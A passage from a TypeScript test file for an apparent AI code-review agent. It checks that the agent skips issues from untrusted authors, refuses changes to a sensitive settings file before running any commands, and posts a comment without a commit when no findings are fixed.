    it("[FD-AGT-108] keeps the untrusted-author rule and refuses a sensitive change before any check runs", async () => {
      expect(
        (await run({ input: revise, issue: detail({ authorAssociation: "NONE" }) })).result,
      ).toEqual({
        _tag: "skipped",
        detail: "not-applicable: author-not-trusted",
      });
      const { result, log } = await run({
        input: revise,
        changed: ["packages/x/src/a.ts", ".claude/settings.json"],
      });
      expect(result).toEqual({
        _tag: "failure",
        reason: "writeback: sensitive-not-opted-in .claude/settings.json",
      });
      expect(log.commands).toEqual([]);
    });

    it("[FD-AGT-109] writes a comment with no commit when nothing is fixed", () => {
      const findings = parseReviewFindings(REVIEW_BODY);
      expect(revisionComment(findings, [], null).endsWith(REVISION_MARKER)).toBe(true);
    });
  });
});
